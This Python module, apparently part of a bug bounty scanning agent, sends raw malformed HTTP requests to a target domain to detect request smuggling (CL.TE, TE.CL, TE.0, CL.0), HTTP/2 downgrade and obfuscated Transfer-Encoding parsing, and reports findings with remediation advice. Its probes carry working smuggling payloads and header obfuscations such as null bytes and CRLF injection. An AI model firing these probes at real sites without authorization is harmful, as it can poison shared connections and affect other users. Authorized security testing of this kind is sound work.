"""
Bug Bounty Agent - HTTP Request Smuggling Scanner
Detects CL.TE, TE.CL, TE.0, CL.0 variants.
TE.0 was #3 top web hacking technique of 2024 — affected thousands of Google Cloud sites.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

import asyncio
import logging
import socket
import ssl
import time
import urllib.parse
from typing import Optional

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# ──────────────────────────────────────────────
# RAW SOCKET SMUGGLING PROBES
# We need raw sockets because httpx normalises headers
# ──────────────────────────────────────────────

def _build_raw_request(host: str, path: str, headers: list[tuple[str, str]], body: bytes = b"") -> bytes:
    """Build a raw HTTP/1.1 request from parts."""
    lines = [f"POST {path} HTTP/1.1"]
    lines.append(f"Host: {host}")
    for name, val in headers:
        lines.append(f"{name}: {val}")
    lines.append("")
    lines.append("")
    raw = "\r\n".join(lines).encode("ascii") + body
    return raw


async def _raw_send(host: str, port: int, data: bytes, use_tls: bool = True, timeout: float = 10.0) -> tuple[bytes, float]:
    """Send raw bytes to host:port, return (response_bytes, elapsed_seconds)."""
    loop = asyncio.get_event_loop()
    start = time.time()
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, port, ssl=ssl.create_default_context() if use_tls else None),
            timeout=timeout
        )
        writer.write(data)
        await writer.drain()

        response = b""
        try:
            while True:
                chunk = await asyncio.wait_for(reader.read(4096), timeout=timeout)
                if not chunk:
                    break
                response += chunk
                if len(response) > 65536:
                    break
        except (asyncio.TimeoutError, ConnectionError):
            pass

        elapsed = time.time() - start
        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass
        return response, elapsed
    except Exception as e:
        return b"", time.time() - start


def _parse_status(resp: bytes) -> int:
    """Extract HTTP status code from raw response."""
    try:
        first_line = resp.split(b"\r\n", 1)[0].decode("ascii", errors="replace")
        parts = first_line.split(" ", 2)
        return int(parts[1]) if len(parts) >= 2 else 0
    except Exception:
        return 0


# ──────────────────────────────────────────────
# SMUGGLING VARIANT PROBES
# ──────────────────────────────────────────────

async def _probe_cl_te(host: str, port: int, use_tls: bool, path: str = "/") -> dict:
    """
    CL.TE: Front-end uses Content-Length, back-end uses Transfer-Encoding.
    Send a request where CL says body is short but TE chunked says there's more.
    If the back-end processes the TE chunked leftover as a new request, smuggling works.
    """
    result = {"variant": "CL.TE", "vulnerable": False, "evidence": "", "confidence": 0}

    # Probe: CL says 4 bytes but TE chunked includes a prefix for the next request
    smuggle_body = b"1\r\nZ\r\n0\r\n\r\n"
    # CL is set smaller than the actual chunked body to see differential parsing
    raw = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(smuggle_body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"User-Agent: {USER_AGENTS[0]}\r\n"
        f"\r\n"
    ).encode("ascii") + smuggle_body

    resp, elapsed = await _raw_send(host, port, raw, use_tls, timeout=15)
    status = _parse_status(resp)

    # Now send a timing-based probe — smuggle a partial request that should delay the next
    timing_body = b"1\r\nG\r\n0\r\n\r\nGET /hopefully404_smuggle HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n"
    timing_raw = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 6\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"User-Agent: {USER_AGENTS[0]}\r\n"
        f"\r\n"
    ).encode("ascii") + timing_body

    resp2, elapsed2 = await _raw_send(host, port, timing_raw, use_tls, timeout=15)
    status2 = _parse_status(resp2)

    # Differential analysis
    if status2 == 404 and status != 404:
        result["vulnerable"] = True
        result["evidence"] = f"Smuggled request returned 404 (normal: {status}). Response poisoned."
        result["confidence"] = 85
    elif elapsed2 > elapsed + 5:
        result["vulnerable"] = True
        result["evidence"] = f"Timing differential: normal={elapsed:.1f}s, smuggled={elapsed2:.1f}s (>{elapsed+5:.1f}s delay)"
        result["confidence"] = 70
    elif status in (400, 501) and b"chunked" in resp.lower():
        result["evidence"] = f"Server returned {status} with chunked mention — may reject TE"
        result["confidence"] = 20

    return result


async def _probe_te_cl(host: str, port: int, use_tls: bool, path: str = "/") -> dict:
    """
    TE.CL: Front-end uses Transfer-Encoding, back-end uses Content-Length.
    """
    result = {"variant": "TE.CL", "vulnerable": False, "evidence": "", "confidence": 0}

    smuggle_body = b"0\r\n\r\nGET /te_cl_smuggle_test HTTP/1.1\r\nHost: " + host.encode() + b"\r\nContent-Length: 10\r\n\r\n"
    cl_value = len(smuggle_body) + 50  # CL larger than what TE sees (0\r\n\r\n = 5 bytes)

    raw = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {cl_value}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"User-Agent: {USER_AGENTS[0]}\r\n"
        f"\r\n"
    ).encode("ascii") + smuggle_body

    resp, elapsed = await _raw_send(host, port, raw, use_tls, timeout=15)
    status = _parse_status(resp)

    # Check if we get the smuggled request's response
    if b"te_cl_smuggle_test" in resp or status == 404:
        # Second confirmation — send a normal request right after
        normal_raw = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"User-Agent: {USER_AGENTS[0]}\r\n"
            f"\r\n"
        ).encode("ascii")
        resp2, _ = await _raw_send(host, port, normal_raw, use_tls, timeout=10)
        status2 = _parse_status(resp2)

        if status2 == 404 or b"te_cl_smuggle_test" in resp2:
            result["vulnerable"] = True
            result["evidence"] = f"Follow-up request poisoned (status={status2}). TE.CL confirmed."
            result["confidence"] = 85
        elif status == 404:
            result["evidence"] = f"Smuggled path caused 404 — possible TE.CL"
            result["confidence"] = 50

    return result


async def _probe_te_0(host: str, port: int, use_tls: bool, path: str = "/") -> dict:
    """
    TE.0: Transfer-Encoding is sent but back-end ignores it entirely (reads CL=0 or no body).
    Top technique of 2024 — affected thousands of Google Cloud sites.
    The trick: send TE:chunked but the back-end treats body as part of the next request.
    """
    result = {"variant": "TE.0", "vulnerable": False, "evidence": "", "confidence": 0}

    # Various TE header obfuscation techniques
    te_variants = [
        "Transfer-Encoding: chunked",
        "Transfer-Encoding:  chunked",  # extra space
        "Transfer-Encoding: chunked\r\nTransfer-encoding: x",  # duplicate
        "Transfer-Encoding:\tchunked",  # tab
        "Transfer-Encoding: chunked\x00",  # null byte
        " Transfer-Encoding: chunked",  # leading space
        "Transfer-Encoding: Chunked",  # case variation
    ]

    for te_header in te_variants:
        body = b"0\r\n\r\nGET /te0_smuggle_test HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n"
        raw = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Length: 0\r\n"
            f"{te_header}\r\n"
            f"User-Agent: {USER_AGENTS[0]}\r\n"
            f"\r\n"
        ).encode("ascii") + body

        resp, elapsed = await _raw_send(host, port, raw, use_tls, timeout=12)
        status = _parse_status(resp)

        if b"te0_smuggle_test" in resp:
            result["vulnerable"] = True
            result["evidence"] = f"TE.0 via header variant '{te_header.split(chr(13))[0]}' — smuggled path reflected"
            result["confidence"] = 90
            break

        # Timing-based: if CL=0 is used, the body should be ignored.
        # But if TE is used, the body is processed and may cause a delay.
        if elapsed > 8:
            result["evidence"] = f"Possible TE.0: unusual delay ({elapsed:.1f}s) with CL:0 + TE variant"
            result["confidence"] = max(result["confidence"], 40)

    return result


async def _probe_cl_0(host: str, port: int, use_tls: bool, path: str = "/") -> dict:
    """
    CL.0: Content-Length present but back-end ignores it (e.g. for GET-like methods or certain paths).
    The body overflows into the next request pipeline.
    """
    result = {"variant": "CL.0", "vulnerable": False, "evidence": "", "confidence": 0}

    # Send POST with a body that's actually a second smuggled request
    smuggled = f"GET /cl0_smuggle_test HTTP/1.1\r\nHost: {host}\r\n\r\n"
    body = smuggled.encode("ascii")

    raw = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"User-Agent: {USER_AGENTS[0]}\r\n"
        f"Connection: keep-alive\r\n"
        f"\r\n"
    ).encode("ascii") + body

    resp, elapsed = await _raw_send(host, port, raw, use_tls, timeout=12)

    # Look for multiple HTTP responses (the smuggled request would create a second one)
    responses = resp.split(b"HTTP/1.")
    if len(responses) > 2:
        result["vulnerable"] = True
        result["evidence"] = f"Multiple HTTP responses received ({len(responses)-1}) — CL.0 body overflow"
        result["confidence"] = 80
    elif b"cl0_smuggle_test" in resp:
        result["vulnerable"] = True
        result["evidence"] = "Smuggled path reflected in response"
        result["confidence"] = 85

    return result


# ──────────────────────────────────────────────
# H2.CL DOWNGRADE DETECTION (HTTP/2 -> HTTP/1.1)
# ──────────────────────────────────────────────

async def _detect_h2_downgrade(domain: str) -> dict:
    """
    Check if the server supports HTTP/2 and might downgrade to HTTP/1.1 to a backend.
    If so, H2.CL smuggling may be possible (send CL in HTTP/2 frame, backend uses it).
    """
    result = {"h2_supported": False, "downgrade_possible": False, "evidence": ""}

    try:
        async with httpx.AsyncClient(http2=True, verify=False, timeout=10) as client:
            resp = await client.get(f"https://{domain}/", headers={"User-Agent": USER_AGENTS[0]})
            if resp.http_version == "HTTP/2":
                result["h2_supported"] = True
                # Check if backend behaves like HTTP/1.1 (via Server header, etc.)
                server = resp.headers.get("server", "").lower()
                via = resp.headers.get("via", "").lower()
                if "1.1" in via or any(p in server for p in ["apache", "nginx", "gunicorn"]):
                    result["downgrade_possible"] = True
                    result["evidence"] = f"HTTP/2 frontend, backend may be HTTP/1.1 (via: {via}, server: {server})"
    except Exception:
        pass

    return result


# ──────────────────────────────────────────────
# HEADER OBFUSCATION TESTS
# ──────────────────────────────────────────────

async def _test_te_obfuscation(host: str, port: int, use_tls: bool, path: str = "/") -> list[dict]:
    """Test various Transfer-Encoding obfuscation techniques for differential parsing."""
    findings = []

    obfuscations = [
        ("Tab separator", "Transfer-Encoding:\tchunked"),
        ("Extra space", "Transfer-Encoding:  chunked"),
        ("CRLF injection", "Transfer-Encoding: chunked\r\nX-Ignored: "),
        ("Case variant", "Transfer-Encoding: Chunked"),
        ("Trailing whitespace", "Transfer-Encoding: chunked "),
        ("Line folding", "Transfer-Encoding:\r\n chunked"),
        ("Double TE", "Transfer-Encoding: chunked\r\nTransfer-Encoding: identity"),
        ("Null byte", "Transfer-Encoding: chunke\x00d"),
        ("UTF-8 space", "Transfer-Encoding:\xc2\xa0chunked"),
    ]

    for name, te_header in obfuscations:
        body = b"1\r\nX\r\n0\r\n\r\n"
        raw = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Length: 0\r\n"
            f"{te_header}\r\n"
            f"User-Agent: {USER_AGENTS[0]}\r\n"
            f"\r\n"
        ).encode("latin-1", errors="replace") + body

        resp, elapsed = await _raw_send(host, port, raw, use_tls, timeout=8)
        status = _parse_status(resp)

        # If server processes chunked body (200 OK), TE was parsed.
        # If server ignores (400 or CL=0 behavior), TE was not parsed.
        if status in (200, 301, 302, 303, 307, 308):
            findings.append({
                "obfuscation": name,
                "te_header": te_header.split("\r\n")[0],
                "status": status,
                "te_parsed": True,
            })
        elif status == 400:
            findings.append({
                "obfuscation": name,
                "te_header": te_header.split("\r\n")[0],
                "status": status,
                "te_parsed": False,
            })

    return findings


# ──────────────────────────────────────────────
# MAIN ENTRY POINT
# ──────────────────────────────────────────────

async def hunt_request_smuggling(domain: str, endpoints: list = None) -> dict:
    """
    Full HTTP request smuggling scan.
    Tests CL.TE, TE.CL, TE.0, CL.0, H2 downgrade, and TE obfuscation.
    """
    results = {
        "findings": [],
        "tested": 0,
        "variants_checked": [],
        "h2_info": {},
        "te_obfuscation": [],
    }

    # Determine host, port, TLS
    host = domain.split("/")[0].split(":")[0]
    use_tls = True
    port = 443

    # Check if HTTP works
    try:
        async with httpx.AsyncClient(verify=False, timeout=8) as client:
            resp = await client.get(f"https://{host}/", headers={"User-Agent": USER_AGENTS[0]})
    except Exception:
        try:
            async with httpx.AsyncClient(verify=False, timeout=8) as client:
                resp = await client.get(f"http://{host}/", headers={"User-Agent": USER_AGENTS[0]})
            use_tls = False
            port = 80
        except Exception:
            return results

    paths_to_test = ["/"]
    if endpoints:
        for ep in endpoints[:3]:
            try:
                parsed = urllib.parse.urlparse(ep)
                if parsed.path and parsed.path != "/":
                    paths_to_test.append(parsed.path)
            except Exception:
                pass

    # Run all variant probes
    for path in paths_to_test[:2]:
        probe_tasks = [
            _probe_cl_te(host, port, use_tls, path),
            _probe_te_cl(host, port, use_tls, path),
            _probe_te_0(host, port, use_tls, path),
            _probe_cl_0(host, port, use_tls, path),
        ]

        probe_results = await asyncio.gather(*probe_tasks, return_exceptions=True)
        results["tested"] += 4

        for pr in probe_results:
            if isinstance(pr, Exception):
                continue
            results["variants_checked"].append(pr["variant"])

            if pr.get("vulnerable"):
                severity = "critical" if pr["confidence"] >= 70 else "high"
                results["findings"].append({
                    "type": f"HTTP Request Smuggling ({pr['variant']})",
                    "severity": severity,
                    "location": f"https://{host}{path}" if use_tls else f"http://{host}{path}",
                    "evidence": pr["evidence"],
                    "payload": f"Variant: {pr['variant']}",
                    "remediation": (
                        "Normalize Transfer-Encoding handling between front-end and back-end. "
                        "Disable HTTP/1.1 connection reuse if possible. Use HTTP/2 end-to-end."
                    ),
                    "confidence": pr["confidence"],
                })
            elif pr.get("evidence") and pr["confidence"] >= 30:
                results["findings"].append({
                    "type": f"Potential HTTP Request Smuggling ({pr['variant']})",
                    "severity": "medium",
                    "location": f"https://{host}{path}" if use_tls else f"http://{host}{path}",
                    "evidence": pr["evidence"],
                    "payload": f"Variant: {pr['variant']}",
                    "remediation": "Investigate differential HTTP parsing between proxy layers.",
                    "confidence": pr["confidence"],
                })

    # HTTP/2 downgrade check
    h2_result = await _detect_h2_downgrade(host)
    results["h2_info"] = h2_result
    if h2_result.get("downgrade_possible"):
        results["findings"].append({
            "type": "HTTP/2 Downgrade (H2.CL Smuggling Risk)",
            "severity": "medium",
            "location": f"https://{host}/",
            "evidence": h2_result["evidence"],
            "payload": "HTTP/2 -> HTTP/1.1 downgrade detected",
            "remediation": "Use HTTP/2 end-to-end. Avoid H2-to-H1 translation proxies.",
            "confidence": 55,
        })

    # TE obfuscation tests
    try:
        te_results = await _test_te_obfuscation(host, port, use_tls)
        results["te_obfuscation"] = te_results
        results["tested"] += len(te_results)

        # Check for differential parsing (some obfuscations parsed, some not)
        parsed_set = {r["obfuscation"] for r in te_results if r.get("te_parsed")}
        unparsed_set = {r["obfuscation"] for r in te_results if not r.get("te_parsed")}
        if parsed_set and unparsed_set:
            results["findings"].append({
                "type": "TE Header Obfuscation Differential",
                "severity": "high",
                "location": f"https://{host}/" if use_tls else f"http://{host}/",
                "evidence": f"TE parsed for: {', '.join(list(parsed_set)[:3])}. Not parsed for: {', '.join(list(unparsed_set)[:3])}",
                "payload": "Differential TE parsing enables smuggling",
                "remediation": "Standardize Transfer-Encoding parsing across all proxy layers.",
                "confidence": 70,
            })
    except Exception as e:
        logger.debug(f"TE obfuscation test error: {e}")

    return results


if __name__ == "__main__":
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "example.com"
    result = asyncio.run(hunt_request_smuggling(target))
    print(f"Findings: {len(result['findings'])}")
    for f in result["findings"]:
        print(f"  [{f['severity'].upper()}] {f['type']}: {f['evidence'][:80]}")
